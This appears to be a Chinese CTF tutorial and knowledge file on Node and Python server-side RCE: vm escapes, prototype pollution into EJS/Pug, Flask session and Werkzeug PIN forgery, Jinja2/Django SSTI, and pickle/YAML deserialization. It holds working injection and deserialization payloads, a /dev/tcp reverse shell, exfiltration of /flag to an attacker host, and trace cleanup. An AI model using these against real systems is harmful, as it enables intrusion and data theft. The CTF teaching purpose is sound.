---
title: CTF Web - Node 与 Python 服务端 RCE：vm 逃逸、模板注入与反序列化
categories:
  - web
topics:
  - Node.js vm
  - 原型链污染
  - EJS
  - Pug
  - Flask session
  - Werkzeug PIN
  - Jinja2 SSTI
  - pickle
  - PyYAML
signals:
  - express
  - ejs
  - pug
  - prototype pollution
  - flask
  - werkzeug
  - django
  - pickle
  - yaml
load_when: 题目是 Express/Node 或 Flask/Django 服务，存在原型污染、模板渲染、调试控制台、pickle/YAML 反序列化，需要 RCE 或读文件。
---

# CTF Web - Node 与 Python 服务端 RCE：vm 逃逸、模板注入与反序列化

> **适用版本**: Node 18–22，Express 4.18–5.x，EJS 3.1.4，Pug 3.0，Flask 2.3–3.1，Django 4.2–5.2，Jinja2 3.1，PyYAML 5.4–6.0
> **最后更新**: 2026-12-14
> **覆盖**: Node `vm` 逃逸与原型链、EJS/Pug 模板注入、Flask session 伪造与 Werkzeug PIN、Jinja2/Django SSTI、pickle/PyYAML 反序列化、利用后的读文件与回连
> **参考**: HackTricks、PortSwigger 模板注入、Flask/Werkzeug 文档、Python pickle 文档、nodejsscan
> **边界**: 原型污染在框架路由层的利用见 `knowledge/web-node-prototype-memshell.md`；Jinja2 通用 SSTI 见 `knowledge/web-ssti-deep.md`；PHP 侧无文件 RCE 见 `knowledge/web-php-fileless-rce.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

先判断语言与框架，再判断「哪一层能把数据变成代码」：

| 信号 | 语言/框架 | 利用方向 |
| --- | --- | --- |
| `X-Powered-By: Express` | Node/Express | 原型污染、模板注入 |
| 页面报错含 `at ... (node:internal` | Node | 读源码找 `eval`/`vm` |
| Cookie `session=eyJ...` | Flask | 伪造 session / `SECRET_KEY` |
| 报错含 `Werkzeug/3.x` | Flask | 调试器 PIN |
| `csrftoken` + `sessionid` | Django | `DEBUG`、`settings` 泄露 |
| `{{7*7}}` 返回 `49` | Jinja2/Twig | SSTI → RCE |
| 上传 `.pkl`/`.yaml` | Python | 反序列化 |
| 输入被 `eval`/`Function` 拼接 | Node | 直接执行 |

判读要点：**模板与反序列化是两条独立入口**，不要一看到 Python 就只试 SSTI。CTF 里「pickle 上传」和「SSTI」常同时出现，前者更直接。

```bash
curl -sI http://target/ | grep -i -E 'server|x-powered-by'
curl -s http://target/ | grep -oE 'csrfmiddlewaretoken|csrftoken|session=[^;]+'
curl -s 'http://target/?name={{7*7}}' | grep -o '49'
```

### 现象与推断

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `{{7*7}}` → `49`，`${7*7}` → 原样 | Jinja2 | 走 SSTI 到 `os.popen` |
| `${7*7}` → `49` | 前端模板或 Node 模板 | 区分 EJS/Pug/Handlebars |
| 报错回显堆栈与源码行 | `DEBUG=True` | 找 `SECRET_KEY` 与源码 |
| 上传后返回 JSON 解析错误 | 服务端解析用户文件 | 试 pickle/YAML |
| 输入被拼进 `new Function` | Node `vm` | 逃逸到 `process` |
| Cookie 可解出明文但签名失败 | Flask | 爆 `SECRET_KEY` |

推断的关键是「数据进入执行环境的路径」：模板字符串、`eval`、反序列化、命令拼接。四类对应四种 payload 形态。

## 核心知识点

### 1. Node `vm` 与沙箱逃逸

`vm.runInNewContext` 不是安全边界，逃逸的核心是「拿到宿主 realm 的构造器」：

| 逃逸路径 | 原理 | 版本影响 |
| --- | --- | --- |
| `this.constructor.constructor('return process')()` | 沙箱内对象的构造器指向宿主 `Function` | 全版本 |
| `({}).constructor.constructor` | 同上，用对象字面量 | 全版本 |
| `import('node:child_process')` | 动态 import 绕过 require 白名单 | Node 12.17+ |
| `process.mainModule.require` | 主模块引用 | Node <14.0 常见 |
| `Error.prepareStackTrace` | 从 stack 拿 `caller` | 需 `--allow-natives-syntax` 之外的路径 |
| `Proxy` + `getPrototypeOf` | 触发宿主 trap | 依赖实现 |

**为什么这么排**：前两行是「同一个原语的不同写法」，最通用；中间两行是「模块加载」路径，取决于 `require` 是否被禁用；后两行是「边缘技巧」，只在特定版本或特定沙箱实现里有效。做题顺序：先试 `this.constructor.constructor`，不行再试 `import()`，最后才走冷门路径。

`vm` 的隔离只隔离「全局对象」，不隔离「原型链」。沙箱里 `this` 指向沙箱 global，但它的 `constructor` 链最终指向宿主的 `Function` 构造器，于是 `Function('return process')()` 直接拿到宿主 `process`。

`vm2` 曾经是「安全沙箱」的代名词，但 2023 年爆出多个沙箱逃逸（CVE-2023-29017、CVE-2023-37466 等），作者已停止维护。看到 `vm2` 就当「任意代码执行」处理。

`--experimental-permission`（Node 20+）能限制文件系统与子进程，但默认不开；CTF 环境几乎不会开。

`import('node:child_process')` 是 ESM 动态导入，绕过 `require` 被删的情况；若沙箱禁用了 `import`，可试 `process.binding`（Node 内部 API，多数版本可用）。

逃逸成功的判据是「拿到的是宿主 process，不是沙箱内的假对象」：打印 `process.pid` 与宿主 `ps` 对得上，或读 `/proc/self/environ` 能看到宿主环境变量。

常见「假沙箱」陷阱：题目把 `process` 从沙箱 global 里删掉，但 `this` 仍是沙箱对象，`constructor` 链还在；另一种是「用 Proxy 包装 global」，此时 `getPrototypeOf` 可能抛错，改用 `Reflect.get` 逐层摸。

### 2. Node 原型链污染到 RCE

原型污染本身只是「改数据」，要变成 RCE 需要「有代码把被污染的值当代码用」：

| 汇点 | 触发方式 | 典型库 |
| --- | --- | --- |
| `child_process.exec` 的 `shell` 选项 | 污染 `Object.prototype.shell` | `child_process` |
| `spawn` 的 `env`/`argv0` | 污染 `argv0` 或 `env` | `child_process` |
| EJS `outputFunctionName` | 污染后渲染即执行 | `ejs` |
| Pug `settings['view options']` | 污染后编译期执行 | `pug` |
| `require` 的路径 | 污染 `main` 或解析缓存 | 少见 |
| Express `res.render` 的 `settings` | 污染视图选项 | `express` |

**为什么这么排**：前两行是「命令执行参数」类，最直接；中间三行是「模板引擎」类，是 CTF 高频；最后一行是「框架选项」类，依赖具体版本。做题顺序：先找 `exec`/`spawn` 调用，再找模板渲染，最后才看框架内部。

`Object.prototype.shell = '/bin/sh'` 之所以有效，是因为 `exec` 在未显式传 `shell` 时读 `options.shell ?? true`，而 `options` 是普通对象，原型链上的值会被读到。

`child_process.spawn` 的 `argv0` 污染：`spawn('ls')` 不传 `argv0` 时用 `options.argv0`，污染后可以把「程序名」改成任意值——但真正执行的是 `ls`，所以这条更多用于「参数注入」而非直接执行。

EJS 的 `outputFunctionName` 会被拼进生成的函数体：`var __append_<name> = ...`。污染成 `x;process.mainModule.require('child_process').execSync('id');//` 就能在渲染时执行。

Pug 的 `settings['view options']` 在编译期被读取，污染成恶意对象后，`pug.compile` 阶段就会执行 `Function` 构造。

原型污染的入口通常是「深合并」：`lodash.merge`、`Object.assign` 的递归版本、`qs` 的 `allowPrototypes`。`__proto__`、`constructor.prototype`、`prototype` 三种键名都要试。

### 3. Node 模板引擎：EJS、Pug 与 Handlebars

模板引擎的「编译期」与「渲染期」都可能执行代码：

| 引擎 | 语法 | 注入点 |
| --- | --- | --- |
| EJS | `<%= %>`/`<% %>` | 用户内容进模板源 |
| Pug | 缩进 + `#{ }` | `settings` 污染、`- var` 注入 |
| Handlebars | `{{ }}` | 原型链访问、`lookup` |
| Nunjucks | `{{ }}` | `range`/`cycler` 沙箱逃逸 |
| Mustache | `{{ }}` | 逻辑少，主要 XSS |
| doT | `{{= }}` | 编译期 `new Function` |

**为什么这么排**：前两行是 CTF 最常见的两个，注入方式不同（源注入 vs 选项污染）；中间三行是「逻辑模板」，逃逸点在于「能否访问构造器」；最后一行是「编译型」，直接生成函数。做题顺序：先用语法探测引擎，再按引擎找注入点。

EJS 的 `<%= %>` 默认转义，`<%- %>` 不转义；`<% %>` 是「脚本块」，里面是任意 JS。用户内容若能进模板源，`<% %>` 就是直接执行。

EJS 3.x 的 `include` 用相对路径解析，`include('../')` 可读上层文件；`root` 选项限制了基目录，但 `../` 仍可能越界（取决于版本）。

Pug 的 `#{ }` 在渲染期求值，`- var x = ...` 在编译期执行；用户内容进模板源时，`- ` 开头的一行就是代码。

Handlebars 本身逻辑弱，但 `{{#with "s" as |string|}}` 这类「原型链访问」能摸到 `constructor`；Handlebars 4.x 已修复大部分，5.x 仍要小心自定义 helper。

Nunjucks 的 `range`、`cycler`、`joiner` 等全局对象可被用来构造「函数调用链」，是 SSTI 的经典路径。

模板注入的通用判断顺序：先确认「输入是否进模板源」（回显 `{{7*7}}` 是 49 说明进了模板引擎，不是简单替换）；再确认「引擎是否有沙箱」（Handlebars 4.x+ 默认无构造器访问，Nunjucks 默认有）；最后才拼执行链。

EJS 的 `<%= %>` 与 `<%- %>` 差别在转义；如果回显里出现 `&lt;`，说明是 `<%= %>`，payload 要走「不产生特殊字符的表达式」。Pug 的缩进敏感，payload 里多一个空格就会编译失败，构造时先用 `pug.compileFile` 本地验证。

### 4. Flask session 伪造与 Werkzeug PIN

Flask 的 session 是「客户端签名 Cookie」，签名密钥泄露即可伪造任意身份：

| 环节 | 内容 | 工具 |
| --- | --- | --- |
| Cookie 结构 | `base64(payload).timestamp.signature` | 手工解码 |
| 签名算法 | HMAC-SHA1（旧）/ SHA256（新） | `flask-unsign` |
| 密钥来源 | 源码、环境变量、弱口令 | 字典爆破 |
| 反序列化 | `itsdangerous` 的 JSON serializer | 只影响 payload |
| 调试 PIN | 控制台解锁码 | 公式计算 |
| PIN 依赖 | 用户名、机器 ID、模块路径等 | 读 `/etc/machine-id` |

**为什么这么排**：前三行是「Cookie 三要素」，缺一不可；中间一行是「payload 形态」，决定伪造什么；后两行是「调试器」，是另一条独立入口。做题顺序：先解 Cookie 看结构，再爆密钥，最后才考虑 PIN。

`flask-unsign --decode --cookie '<value>'` 解出 payload；`--unsign --wordlist` 爆密钥；`--sign --cookie "{'admin': True}" --secret '<key>'` 重新签名。

Flask 的默认 serializer 是 `TaggedJSONSerializer`，能表达 `tuple`、`bytes`、`datetime` 等类型；伪造时用 Python 的 `flask.sessions` 模块生成最稳，手拼 base64 容易因分隔符出错。

Werkzeug 调试器的 PIN 由「用户名 + 模块路径 + MAC 地址 + 机器 ID」等派生，公式公开；能读 `/proc/self/cgroup`、`/etc/machine-id`、`/sys/class/net/*/address` 就能本地算出。CTF 里常配合「任意文件读」使用。

PIN 的 `get_pin_and_cookie_name` 在 `werkzeug/debug/__init__.py`，不同版本公式略有差异（3.x 用 `hashlib.sha1` 拼接），算不对时先确认版本。

PIN 的常见依赖项：`getpass.getuser()`、`/etc/machine-id`（或 `/proc/sys/kernel/random/boot_id`）、`/proc/self/cgroup` 的容器 ID、`uuid.getnode()`（MAC）、`sys.platform`、`__file__` 的路径。容器里 `getuser` 常是 `root`，`machine-id` 可能为空，此时公式退化为「用户名 + 模块路径 + MAC」。

Flask 的 session 保护是「完整性」不是「机密性」：payload 是 base64 明文，任何能读 Cookie 的人都能看到内容；密钥泄露等同于「任意身份伪造」。

`itsdangerous` 的签名串格式是 `base64(payload).base64(timestamp).signature`，三段用 `.` 分隔；手拼时容易把 `=` 补位吃掉，用库生成最稳。

### 5. Jinja2/Django 模板注入

SSTI 的本质是「模板里的表达式能访问 Python 对象图」：

| 目标 | payload 片段 | 说明 |
| --- | --- | --- |
| 探测 | `{{7*7}}` | 返回 49 即注入 |
| 读配置 | `{{config}}` | Flask 配置含 `SECRET_KEY` |
| 读全局 | `{{self.__init__.__globals__}}` | 拿到模块全局 |
| 执行 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` | 经典链 |
| 过滤绕过 | `{{''.__class__.__mro__[1].__subclasses__()}}` | 找 `Popen` |
| Django 调试 | `{% debug %}` | 输出调试信息 |
| Django 设置 | `{{ settings.SECRET_KEY }}` | 需 `DEBUG` 或上下文 |
| 无回显 | `{{lipsum.__globals__['os'].popen('id').read()}}` | 同上 |

**为什么这么排**：前两行是「确认与读配置」，成本最低；中间两行是「对象图 → 执行」，是核心链；后两行是「过滤绕过与 Django 专属」，应对 WAF 与框架差异。做题顺序：先 `{{7*7}}`，再 `{{config}}`，最后才拼 RCE 链。

Jinja2 的 `{{ }}` 里可以调用任何「模板上下文可达」的对象；`config`、`request`、`self`、`lipsum`、`cycler`、`joiner`、`namespace` 是常用跳板。

`__subclasses__()` 找 `subprocess.Popen` 的索引随环境变化，写死索引不稳；更稳的是 `''.__class__.__mro__[1].__subclasses__()` 遍历后按名字过滤。

Django 模板默认不允许「调用带参数的方法」，`{{ settings.SECRET_KEY }}` 是属性访问；`{% debug %}` 需要 `DEBUG=True` 且模板上下文允许。

Jinja2 3.x 收紧了 sandbox 的 `is_safe_attribute`，但非 sandbox 环境（默认）不受影响；CTF 里几乎都是默认环境。

`{{config}}` 之所以好用，是因为 Flask 把 `app.config` 注入模板上下文，`SECRET_KEY`、`SQLALCHEMY_DATABASE_URI` 都在里面；拿到密钥后可以伪造 session 或签任意数据。

字符串过滤下的拼接技巧：`{{"".__class__}}` 里的 `" "` 可用 `request.args` 传入；`__globals__` 可用 `|attr('__globals__')` 绕过；`os` 可用 `['os']` 或 `|attr('os')`。

Django 的模板「不能调用带参数的方法」是硬限制，但 `{% include %}`、`{% load %}` 可读模板文件；`{% debug %}` 在 `DEBUG=True` 时输出全部上下文，常直接泄露 flag 或密钥。

### 6. Python 反序列化：pickle、PyYAML 与 jsonpickle

「用户可控的字节流 → 对象还原」就是 RCE：

| 格式 | 危险点 | 利用方式 |
| --- | --- | --- |
| pickle | `__reduce__` 返回可调用对象 | `os.system` |
| PyYAML `yaml.load` | `!!python/object/apply` | 任意函数调用 |
| PyYAML `FullLoader` | 受限但仍可构造对象 | 需具体 gadget |
| jsonpickle | `py/object` 标签 | 还原任意类 |
| marshal | 仅代码对象 | 配合 `exec` |
| dill | 扩展 pickle | 同 pickle |
| shelve | 底层 pickle | 文件读写触发 |

**为什么这么排**：前两行是「最常见、最直接」的两种；中间两行是「受限但仍危险」的两种；后三行是「边缘格式」，出现频率低但同样致命。做题顺序：先看文件头（`\x80\x04` 是 pickle），再看加载函数（`yaml.load` vs `safe_load`）。

pickle 的 `__reduce__` 返回 `(callable, args)`，反序列化时执行 `callable(*args)`；最简 payload 是 `(os.system, ('id',))`。

PyYAML 的 `yaml.load` 在 5.1 后默认 `FullLoader`，`!!python/object/apply:os.system ['id']` 仍可执行；`safe_load` 才安全。

`yaml.unsafe_load` 与 `yaml.load(..., Loader=yaml.UnsafeLoader)` 等价，看到它们就是「任意代码执行」。

jsonpickle 的 `{"py/object": "os.system", "py/args": ["id"]}` 这类结构在 `jsonpickle.decode` 时还原并调用。

pickle 的「协议版本」影响 payload：协议 0 是 ASCII，协议 4/5 是二进制；`pickle.dumps(obj, protocol=4)` 生成的头是 `\x80\x04`。

不同格式的「危险等级」排序：`pickle.loads` > `yaml.load` > `jsonpickle.decode` > `yaml.FullLoader` > `yaml.SafeLoader`（安全）。看到 `SafeLoader` 就不要浪费时间。

pickle 的 `__reduce__` 返回值可以是「字符串」，此时 pickle 会把它当「模块名 + 类名」导入；也可返回 `(copyreg._reconstructor, ...)` 这类冷门 gadget，用于绕过「只允许内置函数」的白名单。

YAML 的 `!!python/object/apply` 与 `!!python/object/new` 都能调用任意函数；若被过滤，可试 `!!python/object/apply:subprocess.check_output` 或 `!!python/object/apply:os.popen`。

marshal 只承载「代码对象」，单独用不能执行；但 `marshal.loads` + `exec` 是「无 pickle 的代码执行」组合，出现在「只禁 pickle 不禁 marshal」的题里。

### 7. 利用后的读文件、回连与清理

拿到执行权后，目标是「稳定拿 flag 并留下最少痕迹」：

| 目标 | 命令/方法 | 注意 |
| --- | --- | --- |
| 读文件 | `open('/flag').read()` | 权限与路径 |
| 列目录 | `os.listdir('/')` | 找 flag 位置 |
| 回连 | `bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'` | 出网限制 |
| DNS 外带 | `curl http://x.attacker/$(cat /flag)` | 无回显时 |
| 反弹 Python | `python3 -c 'import socket...'` | 无 bash 时 |
| 清理 | 删除上传文件、清 shell 历史 | 比赛通常不需要 |

**为什么这么排**：前两行是「就地读取」，最快；中间三行是「外带通道」，按出网能力排序；最后一行是「收尾」，真实对抗才需要。做题顺序：先就地读，读不到再外带。

无回显时优先 DNS：`nslookup $(cat /flag).attacker.com` 比 HTTP 更不易被出网策略拦。

容器内常见路径：`/flag`、`/flag.txt`、`/app/flag`、环境变量 `FLAG`；`env` 与 `find / -name '*flag*'` 一起用。

清理痕迹在 CTF 里通常不必要，但「删除上传的 pickle 文件」能避免二次触发；若题目有「反取证」彩蛋，再考虑日志。

读文件的优先级：先 `cat /flag`，再 `find / -maxdepth 3 -iname '*flag*'`，最后 `env | grep -i flag`。容器里 flag 常挂在 `/flag` 或作为环境变量。

无出网时有三种外带：DNS（`nslookup`/`dig` 的子域）、写静态目录（`/static/`、`/uploads/`）、盲注式（用文件是否存在判断）。三种按「隐蔽性」排序，CTF 里 DNS 最常用。

反弹 shell 的稳定性排序：`bash -i` + `/dev/tcp` > `nc -e` > `python -c socket` > `socat`。目标缺 bash 时用 Python；`nc` 不带 `-e` 时用命名管道。

## 攻击链与解题流程

### Step 1：指纹与入口枚举

**前置条件**：能访问目标；有 `curl`。

**命令**：

```bash
curl -sI http://target/ | grep -iE 'server|x-powered-by|set-cookie'
curl -s http://target/ | grep -oE 'name="[^"]+"|action="[^"]+"'
```

**预期输出**：确认 Node/Flask/Django，列出表单与参数。

**失败分支**：

- 无指纹 → 看 404 页与错误页的框架特征。
- 全是静态页 → 找 API 路由，`/api`、`/debug`、`/console`。
- WAF 拦截 → 换编码或分段。

指纹阶段的目标是「找到数据进入点」：表单、JSON body、上传、URL 参数。每个入口都要记下来，后面逐一试。

### Step 2：探测模板注入

**前置条件**：已找到回显参数。

**命令**：

```bash
curl -s 'http://target/?name={{7*7}}'
curl -s 'http://target/?name=${7*7}'
curl -s 'http://target/?name=<%= 7*7 %>'
```

**预期输出**：某一语法返回 `49`，确定引擎类型。

**失败分支**：

- 全部原样返回 → 可能做了转义，或参数没进模板。
- 返回 500 → 看错误页，可能暴露模板路径。
- 只有前端求值 → 是客户端模板，转 XSS。

引擎判断错会导致 payload 全废：Jinja2 用 `{{ }}`，EJS 用 `<%= %>`，Pug 用 `#{ }`。先用最小表达式确认，再上完整链。

### Step 3：构造 RCE payload

**前置条件**：确认引擎与注入点。

**命令**：

```bash
curl -s --get --data-urlencode "name={{cycler.__init__.__globals__.os.popen('id').read()}}" http://target/
curl -s --get --data-urlencode "name=<%= process.mainModule.require('child_process').execSync('id') %>" http://target/
```

**预期输出**：命令输出回显在页面里。

**失败分支**：

- 关键字被过滤 → 用 `attr`/`[]` 拼接、`request.args` 取参。
- 无回显 → 改 DNS 外带或写文件。
- `os` 不可达 → 换 `subprocess.Popen` 或 `lipsum`。

payload 要「先短后长」：先用 `{{config}}` 确认能读对象，再逐步加链。一次性贴长 payload，出错时不知道断在哪。

### Step 4：反序列化入口

**前置条件**：存在上传或 base64 参数。

**命令**：

```bash
python3 -c "import pickle,os,base64; print(base64.b64encode(pickle.dumps(type('X',(object,),{'__reduce__':lambda s:(os.system,('id',))})())).decode())"
curl -s -X POST --data-binary @payload.pkl http://target/upload
```

**预期输出**：命令执行，或返回执行结果。

**失败分支**：

- 报「invalid load key」→ 协议版本或编码不对。
- 只解析 JSON → 不是 pickle，试 YAML。
- 沙箱限制 → 换 `__reduce__` 里的可调用对象。

反序列化的关键是「找到解析函数」：`pickle.loads`、`yaml.load`、`jsonpickle.decode`。从报错信息能反推用的是哪个。

### Step 5：验证与固化

**前置条件**：已拿到执行或文件读。

**命令**：

```bash
curl -s --get --data-urlencode "name={{config}}" http://target/ | head -20
python3 -c "print(open('/flag').read())"
```

**预期输出**：读到 `SECRET_KEY` 或 flag；利用链可重复。

**失败分支**：

- 只成功一次 → 状态被清理，改用无状态 payload。
- 读不到 flag → 换路径、看环境变量。
- 连接被断 → 换外带通道。

验证阶段要「用最小 payload 复现」：把调试用的长链删掉，只留必需部分，确认仍能成功。这既是「固化」，也是「确认没依赖偶然条件」。

## 常见变体与绕过

- **WAF 过滤关键字**：`attr`、`[]`、字符串拼接。
- **Jinja2 sandbox**：找 `is_safe_attribute` 的漏网属性。
- **禁用 `os`**：用 `subprocess`、`pty`、`platform`。
- **无回显**：DNS、写文件到静态目录。
- **Flask 弱密钥**：字典爆破后伪造 admin。
- **Werkzeug PIN**：读机器信息本地算。
- **Node `vm2` 逃逸**：`Error.prepareStackTrace` 链。
- **Pug 选项污染**：`settings['view options']`。
- **EJS 源注入**：`<%= %>` 直接执行。
- **pickle 协议限制**：降到协议 0 用 ASCII。
- **YAML 安全加载**：找 `FullLoader` 的 gadget。
- **Django `DEBUG`**：`{% debug %}` 泄露设置。

## 工具与脚本模板

- **`flask-unsign`**：Flask session 解码/爆破/重签。
- **`tplmap`**：SSTI 自动探测。
- **`ysoserial`**：Java 反序列化（对照）。
- **`pickle`/`dill`**：构造 payload。
- **`nodejsscan`**：Node 源码静态扫描。
- **`Burp Suite`**：拦截与重放。
- **`curl`**：最小化复现。
- **`Werkzeug PIN` 计算脚本**：本地算 PIN。
- **`jq`**：JSON 处理。
- **`nuclei`**：批量探测。
- **`Docker`**：本地复现环境。
- **自写脚本**：见下，生成 pickle 与 YAML payload。

```python
#!/usr/bin/env python3
"""只读：生成本地验证用的 pickle/YAML payload 字符串（不发送）。"""
import base64
import pickle


class Evil:
    def __reduce__(self):
        return (print, ("pickle-exec-ok",))


def main():
    blob = pickle.dumps(Evil(), protocol=4)
    print("pickle_b64:", base64.b64encode(blob).decode())
    print("yaml:", "!!python/object/apply:print ['yaml-exec-ok']")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 模板语法猜错 | payload 原样回显 | 先 `{{7*7}}` 探引擎 |
| `__subclasses__` 索引写死 | 换环境失效 | 按名字过滤 |
| pickle 协议不匹配 | `invalid load key` | 降协议或改编码 |
| `yaml.safe_load` 当 `load` | payload 不执行 | 确认加载函数 |
| Flask 密钥爆错 | 签名无效 | 确认算法与盐 |
| PIN 公式版本不符 | 算出的 PIN 无效 | 对齐 Werkzeug 版本 |
| 无回显硬等 | 以为失败 | 用 DNS 外带 |
| 只测一个入口 | 漏掉上传 | 枚举全部输入点 |

## 进阶方向

- Jinja2 sandbox 的属性白名单绕过。
- Node `vm` 的「无 Function 构造器」逃逸。
- Flask session 的 `itsdangerous` 版本差异。
- pickle 的「协议 5 out-of-band」技巧。
- 模板引擎的编译缓存投毒。

## 参考来源

- [PortSwigger: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) — 访问于 2026-12-14
- [HackTricks: Flask](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/flask) — 访问于 2026-12-14
- [Flask 文档: Sessions](https://flask.palletsprojects.com/en/stable/quickstart/#sessions) — 访问于 2026-12-14
- [Werkzeug 调试器文档](https://werkzeug.palletsprojects.com/en/stable/debug/) — 访问于 2026-12-14
- [Python pickle 文档](https://docs.python.org/3/library/pickle.html) — 访问于 2026-12-14
- [PyYAML 文档](https://pyyaml.org/wiki/PyYAMLDocumentation) — 访问于 2026-12-14
- [Node.js vm 文档](https://nodejs.org/api/vm.html) — 访问于 2026-12-14
- [flask-unsign](https://github.com/Paradoxis/Flask-Unsign) — 访问于 2026-12-14
